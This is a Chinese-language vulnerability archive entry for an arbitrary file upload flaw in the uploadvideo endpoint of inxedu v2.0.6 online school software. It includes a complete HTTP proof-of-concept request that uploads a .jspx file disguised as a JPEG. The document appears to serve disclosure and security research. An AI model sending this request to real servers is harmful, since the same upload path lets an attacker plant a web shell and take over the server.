---
title: 因酷教育软件开源网校程序uploadvideo任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 因酷教育软件
published: '2025-09-04'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10152.html
biupoc_url: https://poc.biu.life/ti/VMQ4gkw2RaNo8Io2CmRUNxvzwEZS-bkbLxabuoFcwlfI3PKuISL3gijlfHSULo8QI0aO5ZFU-ppJ6NNFsBgTQyVa28SpndfBShkalFljKe5NQMi3kzB9hniG8rsbT6v_dWw
references:
- https://www.ddpoc.com/DVB-2025-10152.html
- https://shu1l.github.io/2021/02/16/ssm-kuang-jia-shen-ji-xue-xi-yin-ku-wang-xiao-zai-xian-jiao-yu-xi-tong-shen-ji/
- https://github.com/AboSteam/POPC/blob/main/%E5%9B%A0%E9%85%B7%E6%95%99%E8%82%B2%E8%BD%AF%E4%BB%B6%E5%BC%80%E6%BA%90%E7%BD%91%E6%A0%A1%E7%A8%8B%E5%BA%8Fgok4%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-7723.html
- https://blog.csdn.net/m0_50125527/article/details/148696807
- https://www.anquanke.com/post/id/197641
---

# 因酷教育软件开源网校程序uploadvideo任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VMQ4gkw2RaNo8Io2CmRUNxvzwEZS-bkbLxabuoFcwlfI3PKuISL3gijlfHSULo8QI0aO5ZFU-ppJ6NNFsBgTQyVa28SpndfBShkalFljKe5NQMi3kzB9hniG8rsbT6v_dWw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：因酷教育软件
- **收录日期**：2025-09-04
- **PoC 状态**：Public

## 描述

因酷教育软件开源网校程序 inxedu v2.0.6组件uploadvideo存在任意文件上传漏洞，攻击者可以利用该漏洞在服务器上执行恶意代码控制整个服务器。

## PoC

```http
POST /video/uploadvideo?param=image&fileType=jpg,gif,png,jpeg,jspx HTTP/1.1

Host: {{Hostname}}

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/png,image/svg+xml,*/*;q=0.8

Accept-Encoding: gzip, deflate

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2

Connection: keep-alive

Content-Length: 416

Content-Type: multipart/form-data; boundary=---------------------------308436435515370414691526924874

Priority: u=4

Upgrade-Insecure-Requests: 1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0



-----------------------------308436435515370414691526924874

Content-Disposition: form-data; name="imgFile"; filename="1.jspx"

Content-Type: image/jpeg



<?xml version="1.0" encoding="UTF-8"?>

<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.1">

    <jsp:directive.page contentType="text/html; charset=UTF-8"/>

    hello

</jsp:root>

-----------------------------308436435515370414691526924874--
```

独立文件：[`pocs/2025/2025_因酷教育软件开源网校程序uploadvideo任意文件上传漏洞.http`](../../pocs/2025/2025_因酷教育软件开源网校程序uploadvideo任意文件上传漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10152.html
- https://shu1l.github.io/2021/02/16/ssm-kuang-jia-shen-ji-xue-xi-yin-ku-wang-xiao-zai-xian-jiao-yu-xi-tong-shen-ji/
- https://github.com/AboSteam/POPC/blob/main/%E5%9B%A0%E9%85%B7%E6%95%99%E8%82%B2%E8%BD%AF%E4%BB%B6%E5%BC%80%E6%BA%90%E7%BD%91%E6%A0%A1%E7%A8%8B%E5%BA%8Fgok4%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-7723.html
- https://blog.csdn.net/m0_50125527/article/details/148696807
- https://www.anquanke.com/post/id/197641
